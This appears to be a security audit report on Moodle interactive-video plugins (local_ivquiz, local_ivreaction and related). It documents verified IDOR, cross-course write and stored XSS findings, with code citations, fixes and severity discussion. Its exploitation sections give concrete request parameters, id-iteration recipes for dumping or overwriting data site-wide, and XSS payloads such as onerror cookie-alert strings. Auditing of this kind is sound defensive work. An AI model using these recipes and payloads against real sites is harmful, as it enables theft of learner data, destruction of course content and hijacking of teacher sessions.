Guards read and found insufficient:
- Service reachability: core lib/db/services.php:984-989 registers core_form_dynamic_form with ajax=true, type=write, no capability. lib/form/classes/external/dynamic_form.php:65-75 gates only on class_exists + is_subclass_of(\core_form\dynamic_form), so local_ivquestion\form is invokable by any logged-in user; process_dynamic_submission() is called at :75 with the caller's parsed formdata.
- Pre-submission gate: lib/form/classes/dynamic_form.php:63-70 runs external_api::validate_context() then check_access_for_dynamic_submission(), both derived from get_context_for_dynamic_submission(). Nothing else runs before the write.
- mod base_form.php:35-38 returns context::instance_by_id(optional_param('contextid')) — caller-supplied. :43-45 require_capability('mod/interactivevideo:addinstance', <that context>). No row lookup, no cm derivation.
- formslib.php:1822-1828: moodleform::optional_param returns $this->_ajaxformdata[$name] directly, so the context and the write target come from the same untrusted POST.
- base_form.php:212-228 registers contextid/type/id/courseid/cmid/annotationid as plain hidden elements. grep for setConstant and freeze( across local_ivquestion/classes and mod base_form.php returns nothing, so set_data defaults do not override submitted values (QuickForm updateValue prefers _submitValues).
- Sink: form.php:66-68 update_record('interactivevideo_items', $fromform) keyed on $fromform->id. db/install.xml TABLE interactivevideo_items declares courseid, cmid, annotationid, contextid, type, title, content, xp, completiontracking, timestamp as columns, so update_record writes all of them; DML silently drops the non-column extras (timestampassist, awardfullpoints, requiremintimeview), so the statement succeeds.
- Only server-side validation is helper.php:290-300, requiring >=2 entries in text1. The 'required' rules on title and content (helper.php:110, :120) are attacker-supplied payload anyway. No context or ownership check.
- Capability distribution: mod db/access.php:31-40 gives mod/interactivevideo:addinstance to manager and editingteacher at CONTEXT_COURSE, confirming "any teacher in any one course".
- Flexbook half verified independently, not by analogy: mod_flexbook/classes/form/base_form.php:35-38 and :43-45 are byte-equivalent in shape (mod/flexbook:addinstance on the caller-supplied contextid), hidden contextid/id/annotationid at :398/:404/:413, and fbform.php:65-67 does update_record('flexbook_items', $fromform) on the caller-supplied id.

Relationship to existing tracking: this is the same defect class as open item 1 in mod_interactivevideo's CLAUDE.md (base_form.php:34-44), inherited rather than introduced by local_ivquestion. It is still worth its own entry because form.php:53-88 and fbform.php:53-90 are independent write sites that a process-level fix in the parent would not reach, and because remediation of base_form must be regression-tested against this override (and the thirteen other local_iv* subclasses) per the dependants trap.

Refutation attempts that failed: no setConstant/freeze on the hidden ids; set_data_for_dynamic_submission (form.php:31-35 -> base_form set_data_default -> helper::prepare_data) re-reads the same caller-supplied id and adds no check; validate_context() only enforces the system-level context restriction and then require_login on the attacker's OWN context, which they legitimately hold; helper::validation checks nothing relational.

</details>

---

### [local_ivquiz] get_report_summary reads any learner's quiz answers site-wide: neither the annotation nor the user ids are tied to the checked module

**Where:** `ivquiz/ajax.php:92-118 (check at 95-96; query at 112-115)`  
**Verification verdict:** CONFIRMED (high confidence)

`local_ivquiz_ajax_require_modcontext($contextid)` resolves a course module from a contextid the caller chose and `require_capability('mod/'.$modname.':viewreport', $modcontext)` is checked against THAT module (ajax.php:95-96). The rows are then selected by `WHERE l.annotationid = :id AND l.userid $inselect` (ajax.php:112-115) where `$id` is a raw `required_param('id', PARAM_INT)` (ajax.php:97) and `$userids` is a raw comma list (ajax.php:93). Neither is constrained to `$cm`, to `$cm->course`, or to any enrolment. `interactivevideo_log.annotationid` is the globally unique `interactivevideo_items.id`, so the id space is site-wide and sequential. Note this is strictly weaker than the mod's own equivalent, which the client actually uses: `interactivevideo_util::get_logs_by_userids()` (locallib.php:1483) resolves the module from the annotationid and narrows the user ids to `$USER->id` unless the caller holds viewreport on THAT module (ajax.php:270-294 of the mod). This action has no caller in the plugin's JS at all — `report-summary.js:124` uses `quiz.getLogs`, the mod's path — so it is dead code that survives only as an unguarded duplicate.

**How it fails:** Who: any user holding `mod/interactivevideo:viewreport` in a single interactive video anywhere on the site (archetypes editingteacher and manager; on most sites also anyone with coursecreator who spins up a throwaway course and adds one IV activity). What they send: POST /local/ivquiz/ajax.php with sesskey, `courseid=<their own course>`, `contextid=<their own IV module context>`, `action=get_report_summary`, `detail=1`, `id=<any interactivevideo_items.id on the site>`, `userids=<any single user id>`. What they get: `report_summary::build_from_logs()` output for that one victim in that foreign course — per-question correct/incorrect, `totalattempts`, and with `detail=1` the `s` map of exactly which option ids that user selected and how often (report_summary.php:85-90, :111-116). Iterating `id` over the item-id range and `userids` over the user table dumps every learner's per-question quiz answers for every course on the site from one teacher account in one course.

**Suggested fix:** Derive the module from the object: load the `interactivevideo_items` row for `$id`, resolve its module with `interactivevideo_util::resolve_item_context($id)`, `require_login($cm->course, false, $cm)`, check `viewreport` against THAT context, and intersect `$userids` with the users actually enrolled/visible in `$cm->course` (as the mod's `get_logs_by_userids` does). Better still, delete the action — nothing calls it.

<details><summary>Independent verification</summary>

**Severity:** Rubric-strict this is medium, not high: the rubric reserves "high" for cross-course read/write available to a user holding only a COMMON capability (e.g. :view), and mod/interactivevideo:viewreport is editingteacher/manager only (verified interactivevideo/db/access.php:50-58) — which is the rubric's own definition of medium ("requires a real capability but is scoped wrongly"). Counter-argument for keeping high: the scoping error converts a single-module capability into a site-wide one with no course, enrolment or group boundary at all, and the leaked data is per-question learner answer detail. Recommend medium-high, or high if the panel weights blast radius over capability rarity. The mechanism itself is not in question either way.

CONFIRMED. I read the full file plus every guard that runs before line 112, and tried three refutation routes; all failed.

Guards that actually run, in order (ivquiz/ajax.php):
- :30-36 — `$courseid = required_param(...)`, `context_course::instance($courseid)`, `require_sesskey()`, `require_course_login($courseid)`. This authenticates the caller into a course THE CALLER NAMES. It never relates $courseid to the contextid, to $cm, or to $id.
- :95 — `local_ivquiz_ajax_require_modcontext($contextid)` (defined :173-185). It asserts only that the context is a context_module and that the module is interactivevideo or flexbook (:180). It does NOT check `$cm->course === $courseid`, and it derives `$logtable` from that caller-chosen module's name (:184).
- :96 — `require_capability('mod/'.$modname.':viewreport', $modcontext)`, i.e. against the caller-chosen module.
- :97 — `$id = required_param('id', PARAM_INT)`, unvalidated.
- :93 — `$userids` via `local_ivquiz_ajax_parse_userids()` (:156-165), which only casts to positive int and dedupes — no enrolment, group or context filter.
- :112-115 — `SELECT l.* FROM {interactivevideo_log} l WHERE l.annotationid = :id AND l.userid $inselect`. `$cm`, `$cm->course` and `$modcontext` are used nowhere in the query or its params. That is the exact defect class: capability checked in one caller-supplied context, object fetched by a different caller-supplied id.

Refutation attempts that failed:
1. "A web service definition or access check gates it." No — the plugin ships no db/services.php (db/ contains only access.php, install.php, uninstall.php, upgrade.php). /local/ivquiz/ajax.php is a directly reachable AJAX_SCRIPT; sesskey is the only extra requirement.
2. "The two sibling actions' ownership guard applies here too." No — `save_attempt_data` (:44-46) and `get_attempt_data` (:81-83) both throw when `$userid != $USER->id`. `get_report_summary` has no equivalent guard; it is the one action of the three that reads other users, and the one with no ownership or scope constraint.
3. "The data returned is aggregate and harmless." No — verified classes/report_summary.php:34-132. With `detail=1` the response carries per-question `t/a/c/i` counters and the `s` map of exactly which option ids that user selected and how often (merged at :85-90 and :111-116). Because the query filters only on annotationid (not on `char1`), it picks up the mod's own `text1` question log as well as ivquiz's `text2` attempt map, so both halves of build_from_logs are populated with real data.

Also confirmed:
- Dead-code claim holds. Grepped the entire plugin: `get_report_summary` appears only at ajax.php:92. The plugin ships no amd/src, and across amd/build the only actions ever posted are `save_attempt_data`, `get_attempt_data` (attempt-store.min.js) and `generate_question` (ai.min.js). report-summary.min.js.map calls `quiz.getLogs`, i.e. the mod's hardened path. completion-keepalive.min.js's dynamic `action:action` posts to /mod/interactivevideo/ajax, not this file, so it cannot reach this branch.
- The weaker-than-the-mod comparison holds. The mod's `get_logs_by_userids` (ajax.php:270-294) resolves the module FROM the annotationid via `interactivevideo_util::resolve_item_context($annotationid)` (:272), checks against that module (:273-274), and narrows `$userids` to `$USER->id` unless viewreport holds there (:277-280). None of that exists in the ivquiz duplicate.
- The coursecreator escalation in the exploitation path is accurate: $CFG->creatornewroleid defaults to editingteacher, so a course creator self-grants viewreport in a throwaway course.

One correction to a supporting citation (does not affect the finding): `interactivevideo_util::get_logs_by_userids()` is declared at interactivevideo/locallib.php:1393, not :1483 (line 1483 is inside an unrelated cm-listing helper). The narrowing behaviour the finding describes lives in the mod's ajax.php:277-280, which the finding cites correctly.

Secondary observation, worth noting but not part of this finding: `local_ivquiz_ajax_require_modcontext()` also never ties $cm to the $courseid used for `require_course_login`, and it selects the log TABLE from the caller-chosen module name — so the same helper lets `flexbook_log` be queried through a request whose courseid is an interactivevideo course, and vice versa. Same helper, same three call sites; the two ownership-guarded actions are protected from it by their `$userid != $USER->id` check, `get_report_summary` is not.

</details>

---

### [local_ivquiz] save_attempt_data inserts interactivevideo_log rows with a caller-chosen annotationid, cmid and completionid

**Where:** `ivquiz/ajax.php:39-75 (check at 41-42; ids read at 47-50; write at 52-73)`  
**Verification verdict:** CONFIRMED (high confidence)

The capability checked is `mod/<modname>:view` on the module the caller named via `contextid` (ajax.php:41-42). The row that is then written is identified by three further caller-supplied integers that are never validated against that module: `$id` -> `annotationid` (ajax.php:47, 62), `$cmid` -> `cmid` (ajax.php:49, 59) and `$completionid` -> `completionid` (ajax.php:48, 66 and 71). `$attemptdata` is `PARAM_RAW` with no length bound (ajax.php:50, 64). Only `userid` is constrained, to `$USER->id` (ajax.php:44-46). This is the exact defect shape the fleet rule names: capability proved against one caller-supplied id, write performed against a different caller-supplied id. `mod/interactivevideo:view` is CAP_ALLOW for the guest, student, teacher, editingteacher and manager archetypes (mod db/access.php:77-87), so the bar is the lowest capability the module has.

**How it fails:** Who: any authenticated user enrolled anywhere that has one interactive video (and, where a course has guest access, an unauthenticated visitor, since `require_course_login` admits guests and the guest archetype holds `:view` — those writes land under userid 1). What they send: POST /local/ivquiz/ajax.php with sesskey, `action=save_attempt_data`, `courseid`+`contextid` naming their OWN activity (so the capability check passes), `userid=<their own id>`, and then `id=<any interactivevideo_items.id on the site>`, `cmid=<any interactivevideo.id>`, `completionid=<0, or any completion row id>`, `attemptdata=<arbitrary JSON, arbitrary size>`. What they change: (a) a `interactivevideo_log` row is created against an interaction in a course or activity they have no access to — including interactions hidden from them by availability restrictions or group rules, since no `uservisible` test is ever run; (b) the row is then served back by the mod's `get_logs_by_userids` (which does not filter on cmid when no `type` is passed, and base.js:1472 passes none) and by this plugin's own `get_report_summary`, so the fabricated per-question attempt counts and option selections appear in that activity's teacher report as the attacker's work; (c) setting `completionid=0` detaches the row from `interactivevideo_util::delete_progress_by_id()`, which deletes log rows by `completionid` (mod locallib.php:1743, 1752) — a teacher who deletes the learner's progress leaves the stored quiz state behind, so the next attempt resumes from it and the 'reset the learner' action silently fails; (d) `text2` is unbounded raw text, one row per distinct annotationid, so a scripted loop writes arbitrarily many arbitrarily large rows into the host module's table.

**Suggested fix:** Read nothing but `$id` from the request. Resolve the item with `interactivevideo_util::resolve_item_context($id)`, `require_login($cm->course, false, $cm)`, `require_capability('mod/interactivevideo:view', $modulecontext)` against that module, and take `cmid` from `$item->annotationid` and `completionid` from the completion row the server itself looks up for `($cm->instance, $USER->id)`. Bound the size of `attemptdata` and validate that it decodes to the expected shape.

<details><summary>Independent verification</summary>

**Correction from the verifier:** save_attempt_data (ivquiz/ajax.php:39-75) checks `mod/<modname>:view` against the module the caller named in `contextid` (:41-42, resolver at :173-184) and then writes an {interactivevideo_log} row identified by three further caller-supplied integers that are never validated against that module: `id` -> annotationid (:47,:62), `cmid` -> cmid (:49,:59), `completionid` (:48,:66,:71), with `attemptdata` as unbounded PARAM_RAW into text2 (:50,:64). Only `userid` is constrained, to $USER->id (:44-46). A user holding only :view on any one interactive video can therefore create or overwrite their own log row against ANY interactivevideo_items.id on the site, including interactions hidden from them by availability or group restrictions, since no uservisible test runs. Correction to sub-claim (b): the fabricated data does not surface in an arbitrary foreign teacher's report. Both read paths query an explicit userid list — the mod's get_logs_by_userids narrows userids to the caller's own unless the reader holds :viewreport (mod ajax.php:278-280), and ivquiz's get_report_summary binds a caller-supplied userids list (ajax.php:105-115) — so a fabricated row is only rendered where the attacker's userid is among the participants the report already queries, i.e. an interaction in a course they are enrolled in but are not entitled to see. Sub-claims (a), (c) and (d) hold as written.

**Severity:** none — high is correct. Not critical: the write requires :view on at least one interactive video (enrolment somewhere, or a guest-accessible course carrying one), and the row is a content-type log, not evidence of completion or a grade, so there is no direct privilege escalation. Not medium: :view is the lowest capability the module has and the write crosses course boundaries, which is the stated high band.

VERIFIED, finding survives.

Guards that run before the write, all read:
- ajax.php:30-36 — courseid is caller-supplied, context_course::instance($courseid), require_sesskey(), require_course_login($courseid). Nothing ties $courseid to the module named by $contextid; the course login is decorative for this action.
- ajax.php:41 -> local_ivquiz_ajax_require_modcontext() at :173-184 — asserts only that the context is a context_module and the modname is interactivevideo or flexbook. It returns $cm but the handler never uses it to validate $id/$cmid.
- ajax.php:42 — require_capability('mod/'.$modname.':view', $modcontext).
- ajax.php:44-46 — userid == $USER->id. This is the ONLY object-derived constraint in the handler.
No form access check, no service definition, no other caller: ajax.php is a top-level AJAX_SCRIPT reachable directly.

Decisive contrast, same table, in the host mod: interactivevideo/ajax.php:251-268 ('save_log') calls interactivevideo_util::resolve_item_context($annotationid) (locallib.php:270-275), checks :view against THAT derived module context, routes cross-user writes through require_user_access(), and passes $item->annotationid as the cmid rather than accepting one from the caller. ivquiz reproduces none of it. This is exactly the fleet defect shape.

Sub-claim verification:
(a) guest path REAL. mod db/access.php:77-87 declares mod/interactivevideo:view with 'guest' => CAP_ALLOW, captype 'read', no riskbitmask, so has_capability's guest restriction (write/RISK_XSS/CONFIG/DATALOSS only) does not block it. public/lib/accesslib.php:998-1002 loads the guest role via get_role_access($guestrole->id), i.e. sitewide access data, so the guest user satisfies the capability in ANY module context, not only the guest-accessible course. Guest sessions carry a sesskey, so :35 is no obstacle. Minor imprecision: an anonymous visitor must first enter as guest (require_course_login does not auto-create the session unless autologinguests), and "userid 1" is only true of a default install where guest is id 1.
(b) OVERSTATED — see corrected_claim. The mechanism cited is real (base.js:1472-1488 sends no `type`, and locallib.php:1409-1414 only adds the cmid predicate when $type is truthy, so annotationid+userid is the whole filter), but both readers bind an explicit userid list and the mod's endpoint narrows to self without :viewreport (mod ajax.php:278-280). Impact is confined to courses where the attacker is already a queried participant.
(c) HOLDS. interactivevideo_util::delete_progress_by_id() deletes logs with $DB->get_records/delete_records('interactivevideo_log', ['completionid' => $recordid]) (locallib.php:1638, 1648); delete_progress_by_ids() the same at :1689, 1699. A row written with completionid=0 is not matched, so it survives a teacher's "delete progress" and the stored quiz state is resumed afterwards. The attacker controls that value directly (:48, :66, :71).
(d) HOLDS. text2 is <FIELD NAME="text2" TYPE="text"> (mod db/install.xml:120) fed by required_param('attemptdata', PARAM_RAW) with no length check. The dedup lookup keys on annotationid+userid+char1='quiz' (:52-56), so one row per distinct annotationid — a loop over item ids writes unbounded rows.

Also confirmed the client normally supplies all three ids from JS state (amd/build/attempt-store.min.js: contextid: annotation.contextid, id: annotation.id, completionid: quiz.completionid, cmid: quiz.cm), i.e. the server trusts values that are entirely browser-side.

Line citations in the original finding are accurate as given.

</details>

---

### [local_ivquiz] process_dynamic_submission updates any interactivevideo_items / flexbook_items row named by the caller

**Where:** `ivquiz/classes/helper.php:539-548 (update at 542, insert at 547), file writes 552-575`  
**Verification verdict:** CONFIRMED (high confidence)

Both quiz forms route their submission here: `form::process_dynamic_submission()` (classes/form.php:51-53, table `interactivevideo_items`) and `fbform::process_dynamic_submission()` (classes/fbform.php:51-56, table `flexbook_items`). Access is decided by the inherited `base_form::check_access_for_dynamic_submission()`, which does `require_capability('mod/interactivevideo:addinstance', ...)` against `context::instance_by_id($this->optional_param('contextid', ...))` — a contextid the caller supplies (mod classes/form/base_form.php:35-45). The write target is a different caller-supplied value: `$fromform->id` comes from the hidden `id` element declared in `base_form::standard_elements()` (mod base_form.php:218-219), and on the submit leg core does not resend the JS `args` — every one of these arrives as an editable hidden input. `helper.php:542` then does `$DB->update_record($table, $fromform)` on that id, writing the whole object, including `annotationid`, `cmid`, `courseid` and `contextid`, all of which are likewise hidden inputs (mod base_form.php:221-228, read at :65-69). Nothing anywhere resolves the module from `id` or asserts that the row belongs to the context that authorised the call. `helper::validation()` (helper.php:589-619) inspects `content`, `numquestions` and `intg3` only.

**How it fails:** Who: any user holding `mod/interactivevideo:addinstance` in one course — a normal editing teacher of a single course, or anyone who can create one. What they send: open the quiz interaction editor in their own activity, then on submit replace the hidden `id` with the `interactivevideo_items.id` of an interaction in any other course (ids are sequential and are exposed in report pages, `get_content` fragment calls and log rows), leaving `contextid` pointing at their own module so the capability check passes. What they change: `update_record` overwrites that foreign row wholesale — `content` (the questions), `title`, `xp`, `completiontracking`, and critically `annotationid`, `cmid`, `courseid` and `contextid`, which are set to the attacker's values. The victim's interaction therefore vanishes from the victim's activity (its `annotationid` now points at the attacker's instance) and reappears, attacker-authored, inside the attacker's own video — a destructive cross-course write plus content theft, reachable from any single teaching role on the site. Iterating `id` from 1 upward wipes every interaction of every type in every course. `helper.php:552` and `:563` additionally issue `delete_area_files($fromform->contextid, ...)` for that id in the attacker's own context.

**Suggested fix:** Authority must come from the row. When `id > 0`, load it first, resolve its module (`interactivevideo_util::resolve_item_context($id)` / the flexbook equivalent), `require_login` + `require_capability('mod/interactivevideo:addinstance'|':edit')` against THAT context, and force `annotationid`, `cmid`, `courseid` and `contextid` onto the values derived from it rather than accepting the posted ones. When `id == 0`, derive them from the single authorised contextid. This is the same fix already applied to `quicksettings_form`, `reset_form`, `bulk_upload_form` and `settings_form` in the mod, and `tests/dynamic_form_context_test.php` there shows how to prove it. Because `base_form` is extended by fourteen `local_iv*` plugins, fix it in `base_form` and in this helper together.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Mechanism and all cited line numbers confirmed. Two corrections to the write-up.

(1) IMPACT — there is no read primitive, so "content theft" is wrong. mod_interactivevideo/classes/form/base_form.php:61-100 (`set_data_default()`) builds every field from `optional_param()` and never loads the row identified by `id` from the database; the editor JS supplies the whole record in the args. On the submit leg the attacker's form therefore carries *their own* content, and `helper.php:542` `update_record` overwrites the victim's row with it. The correct impact is a blind destructive cross-course overwrite and hijack: the victim's `content` (questions), `title` and `xp` are destroyed and replaced with the attacker's, and `annotationid`/`cmid`/`courseid`/`contextid` are rewritten to the attacker's values so the emptied row relocates into the attacker's own video. The attacker never reads the victim's questions.

(2) SCOPE — this is inherited, not introduced by local_ivquiz. Neither `form` nor `fbform` overrides `check_access_for_dynamic_submission()` (verified by grep across classes/; the only override is in questionform.php:43, a different form). The caller-supplied-context decision lives entirely in mod_interactivevideo/classes/form/base_form.php:35-45 and the byte-identical mod_flexbook/classes/form/base_form.php:34-45. Every content type extending those two classes has the same exposure; local_ivquiz's own contribution is routing both tables through a single helper and adding `delete_area_files($fromform->contextid, ..., $fromform->id)` at helper.php:552 and :563. The mod's tracked open finding #1 (`classes/form/base_form.php:34-44`) is the root cause; this should be reported as an instance of it rather than as a distinct ivquiz defect.

Everything else in the claim holds exactly: `courseid`(:40), `cmid`(:41), `annotationid`(:42) and `contextid`(:63) are real columns of interactivevideo_items so `update_record` writes them; `pre_processing_data()` (mod base_form.php:145-156) only adjusts xp/hascompletion/requiremintime; `helper::validation()` (:589-619) inspects only content/numquestions/intg2/intg3 and never binds `id` to the authorising context; core's dynamic_form external call performs no id/context binding beyond `check_access_for_dynamic_submission()`. Iterating `id` from 1 upward does wipe interactions of every type in every course.

**Severity:** high stands, with a caveat worth recording. Strictly by the stated rubric this sits between tiers: the "high" tier specifies "a user with only a common capability (e.g. :view)", and this requires `mod/interactivevideo:addinstance` (or `mod/flexbook:addinstance`) in one course — a real teacher capability, which reads as the "medium: requires a real capability but is scoped wrongly" tier. high is nevertheless the right call on blast radius: a single course's editing teacher can destructively rewrite every interaction row on the site by iterating a sequential integer, and this matches how the fleet already rates the identical shape (mod CLAUDE.md tracks `classes/form/base_form.php:34-44` as high, and the four cousin forms fixed earlier were the same class).

Verified by reading: local_ivquiz/classes/form.php:26-53, classes/fbform.php:26-56, classes/helper.php:52-90 and :532-619; mod_interactivevideo/classes/form/base_form.php:26-100, :145-156, :204-235, :581-587; mod_flexbook/classes/form/base_form.php:41-62; mod_interactivevideo/db/install.xml interactivevideo_items field list.

Refutation attempts made and each defeated:
- Does either ivquiz form override the access check? No — grep over local_ivquiz/classes/ for check_access_for_dynamic_submission returns only questionform.php:43, an unrelated form. form.php and fbform.php inherit unchanged.
- Does mod_flexbook's parent differ from mod_interactivevideo's? No — same optional_param('contextid') + require_capability shape, only the capability name differs.
- Does something sanitise the ids between get_data() and the write? No — pre_processing_data touches three completion fields; process_advanced_settings only builds the `advanced` JSON.
- Does update_record drop the foreign-key-ish fields? No — courseid/cmid/annotationid/contextid are all declared columns of interactivevideo_items, so moodle_database::update_record keeps them.
- Does validation() bind id to a context? No — it only queries for a duplicate exit quiz, and its use of $data['id'] is a not-equal comparison, not an ownership check.
- Does the form load the target row server-side (which would both prove ownership and create a read primitive)? No — set_data_default() is pure optional_param; the only DB read is the `interactivevideo_defaults` lookup on the id==0 branch. This is what forces the impact correction above.

Cited line numbers all resolve. Minor off-by-one only: the claim gives the form-data reads as base_form.php:66-68 for annotationid/courseid; actual is :65 contextid, :67 courseid, :68 cmid, :69 annotationid. Immaterial.

</details>

---

### [local_ivquiz] Stored XSS: a learner-supplied completiondetails.reportView is interpolated unescaped into the teacher's report cell

**Where:** `ivquiz/amd/build/utils.min.js.map:embedded utils.js:420-439 (interpolation at 421-431); entered via amd/build/main.min.js.map -> main.js:164-166 and amd/build/fbmain.min.js.map -> fbmain.js:207`  
**Verification verdict:** CONFIRMED (high confidence)

`renderQuizReportView(details, data)` splits `details.reportView` on `|` and builds an HTML string by template-literal interpolation of six untrusted fragments — into the body (`${viewdata[5]}`), into a class attribute (`<i class="${viewdata[4]}">`), and into a single-quoted `data-bs-title='...'` that is explicitly rendered as HTML because the same element sets `data-bs-html="true"` (utils.js:423-431). No escaping is applied at any point. `details` is `interactivevideo_completion.completiondetails`, which the mod stores as the client sent it: `save_progress` validates only that it is an object with a numeric `id` and clamps `xp` (mod locallib.php:675-694) — every other member, `reportView` included, is persisted verbatim. This plugin does not even go through the base class to send it: `completion-keepalive.js:86-87` and `:104-127` build the payload and POST it directly to the mod's ajax.php. The report cell renderer `renderReportView()` runs on the report page, whose gate is `mod/interactivevideo:viewreport` (RISK_XSS, editingteacher/manager).

**How it fails:** Who: any enrolled student in a course with a quiz interaction. What they send: POST /mod/interactivevideo/ajax.php with sesskey, `action=save_progress`, their own `uid`, the real `id` of the activity and a `completiondetails` JSON whose `id` is a genuine gradable interaction id (required by locallib.php:683-687) and whose `reportView` is `a|b|1|1|" onerror=alert(document.cookie) x="|c` — or, using the html-enabled tooltip title, `a|<img src=x onerror=...>|1|1|i|c`. What they get: the string is stored on their completion row; the next time a teacher opens the activity report, `main.js:165` -> `utils.js:420` writes it into the DOM and the script runs in the teacher's session, which holds `:viewreport` and `:editreport` and, for an editing teacher, `mod/interactivevideo:addinstance` — chaining straight into finding 3 for a site-wide write.

**Suggested fix:** Escape every fragment before interpolation (build the element with `document.createElement` + `textContent`, or run each part through an escaper that also handles quotes, as `manage.js` in the mod now does for the catalog). `viewdata[4]` is an icon class and must be validated against an allowlist, not interpolated. Independently, the mod should not accept `reportView` from the client at all — it is derivable server-side from the stored xp/percent/duration.

<details><summary>Independent verification</summary>

**Severity:** Keep high. The rubric's "stored XSS reachable by a low-privilege user" (medium) describes a low-privilege VICTIM; here the low-privilege user is the ATTACKER and the victim holds mod/interactivevideo:viewreport + :editreport (both RISK_XSS, editingteacher/manager per db/access.php:50-66). Script executing in an editing teacher's session is privilege escalation from :view, which matches the high band.

CONFIRMED at every cited location.

SINK. ivquiz/amd/build/utils.min.js.map -> ../src/utils.js: renderQuizReportView declared at :420, split('|') at :421, template literal :423-431, outer wrapper :432-433, function ends :439. Cited range exact. No escaping helper exists in the module (imports at :24-28 are jquery, core/templates, mod_interactivevideo/report_view formatXpNumber, core_filters/events, core/str). Three sinks, not one:
 - :431 `<span>${viewdata[5]?.trim()}</span>` - direct HTML body injection, needs no quote breakout;
 - :431 `<i class="${viewdata[4]}">` - double-quoted attribute breakout;
 - :423-430 `data${bsAffix}-title='...${viewdata[0..3]}...'` alongside `data${bsAffix}-html="true"`.

CALLERS. main.js:164-166 calls renderQuizReportView unconditionally with NO '##' guard; fbmain.js:203-208 guards '##' at :204 and calls at :207. Cited lines exact. Both are reached from the mod at interactivevideo/amd/src/report.js:378, inside a DataTables column `render` callback; the returned string is inserted as cell HTML (the sibling fallback at report.js:385-393 builds HTML the same way, and the table is instantiated at report.js:427).

SOURCE IS LEARNER-CONTROLLED. report.js:351 parses data.completiondetails from the DB row; the only server-side/JS processing before the sink is report.js:365-371, which does BS4->BS5 attribute renaming only - no escaping. ajax.php:206 reads completiondetails as PARAM_RAW. locallib.php:597-599 validates only that it decodes to an object with a numeric id; :603-607 requires that id to be a real gradable interaction; :612-615 clamps xp. Every other member, reportView included, is stored verbatim (:658-663). Grepping completiondetails across locallib.php shows no format_text/s()/clean_param on any read path.

GATE. ajax.php:193-199: require_capability('mod/interactivevideo:view', $modulecontext) then require_user_access($userid, ...), which returns immediately for the caller's own record - so any enrolled learner can set reportView on their own completion row. completion-keepalive.js:86-87 sets completionDetails.reportView and :104-127 POSTs the payload straight to the mod's ajax.php (postFormKeepalive at :127), confirming the plugin bypasses the base class as claimed. The legitimate 6-part format is produced at quiz-submit-persist.js:296-301 and :310-315, entirely client-side.

VICTIM. report.php:39 -> report_helper::validate_access() (classes/report_helper.php:38-42) -> require_capability('mod/interactivevideo:viewreport'). db/access.php:50-58 declares that capability RISK_XSS with manager + editingteacher archetypes; :59-66 the same for :editreport, which report.php:126 passes to the JS as access.canedit.

ONE REFINEMENT, NOT A REFUTATION. The data-bs-title vector is weakened on Bootstrap 5, whose tooltip applies a default HTML allowlist sanitizer, so `<img onerror>` inside viewdata[0..3] may be stripped there. The ${viewdata[5]} body sink and the class="${viewdata[4]}" breakout bypass any sanitizer entirely, so the exploit stands on its strongest vectors and the claim's second payload example is the reliable one.

SCOPE IS WIDER THAN THE FINDING STATES (strengthens, does not refute). The mod's own interactivevideo/amd/src/type/base.js:1668-1680 carries the identical defect and is worse: :1671-1672 appends `${details.reportView}` verbatim for any string not starting with '##', and the '##' branch (:1673-1680) interpolates rdata[0..2] unescaped into a title attribute and a span body. So every content type falling through to the base renderer is affected. A fix confined to local_ivquiz/amd/src/utils.js closes only one instance of the class; the escaping belongs in the base renderer and in report.js's own fallback branch as well. Any fix must also rebuild amd/build (fleet rule: minified bundle + version.php bump in the same commit).

</details>

---

### [local_ivreaction] Stored XSS: comment bodies are stored raw and rendered with a triple-stash

**Where:** `templates/comment/body.mustache:22 (store: classes/external/post.php:299 and 833)`  
**Verification verdict:** CONFIRMED (high confidence)

`{{{comment.text1.body}}}` renders the body as raw HTML. The value reaches the database untouched: create() at post.php:299 only json_encodes it, edit_comment() at post.php:833 the same, and there is no format_text(), clean_text(), clean_param() or any other sanitiser anywhere in the plugin. On the client the body is taken from a contenteditable div with $form.html() (main.js:490, 521, 594, 629) and re-inserted after only decodeMention/decodeTimestamp regex passes (main.js:1666-1710), which strip nothing. main.js:1722 then re-encodes mentions by interpolating the server-supplied fullname unescaped into an <a> inside that same raw body.

**How it fails:** A learner opens the browser console on the video page and calls the plugin's own service: ReactionService.createComment(M.cfg.contextid, {userid: <self>, cmid: <instance>, annotationid: <item>, char1:'reaction', char2:'comment', intg1: Date.now(), intg2: 0, text1: {body: "<img src=x onerror='...'>", time:0, addTime:false}}). Every learner and every teacher who opens the comment tab of that activity executes it. Teachers are the high-value target: the plugin's own UI hands them mod/interactivevideo:edit-level actions in the same page.

**Suggested fix:** Store the body through clean_text($body, FORMAT_HTML) on create and edit, and render with {{comment.text1.body}} or via format_text() server-side. The triple-stash on comment.userpicture (comment.mustache:34, reply.mustache:31) is fine — that is $OUTPUT->render() output.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Stored XSS: comment bodies are stored raw (classes/external/post.php:299 in create(), :833 in edit_comment(); jsondata is PARAM_RAW at :44 and no clean_text/format_text/clean_param exists anywhere in the plugin) and rendered with a triple-stash at templates/comment/body.mustache:22. The read path is amd/src/main.js renderComment() (:1718) and renderReply() (:1791), which JSON.parse text1 and apply only encodeMention (:1689) and encodeTimestamp (:1710) — regex passes that escape nothing — before Templates.render (:1774, :1820) and jQuery append (:319 and ten other sites). encodeMention itself interpolates the server-supplied fullname unescaped into an <a> at :1691-1692. The only gate is default_validation() (:968-985), which checks mod/interactivevideo:view — an archetype capability held by student and guest, carrying no RISK_XSS bitmask. Additionally, create() inserts the caller's whole JSON array verbatim (:295-302) with cmid, annotationid and userid all caller-supplied and never checked against the authorising context, so the payload can be planted into any interactivevideo activity site-wide; and the same request's htmlmessage reaches $message->fullmessagehtml with FORMAT_HTML in send_notification (:322, :1245-1248), delivered to arbitrary user ids listed in replyto (:340-342).

**Severity:** Keep at high. The literal rubric would place plain "stored XSS reachable by a low-privilege user" at medium, but create() accepts cmid/annotationid from the caller with no derivation from the authorising context, so the payload can be planted into any interactivevideo activity site-wide from a course the attacker is enrolled in. That is cross-course write with only :view, which is high.

Verified line by line.

STORE. post.php:299 create(): $jsondata['text1'] = json_encode($jsondata['text1'] ?? ''); then :302 $DB->insert_record('interactivevideo_log', $jsondata). post.php:833 edit_comment(): $comment['text1'] = json_encode($jsondata['text1']); then :836 update_record. Parameter declared PARAM_RAW at :44 (default_parameters). Grep for clean_text|format_text|clean_param|s( across classes/ and lib.php: no hit on this path.

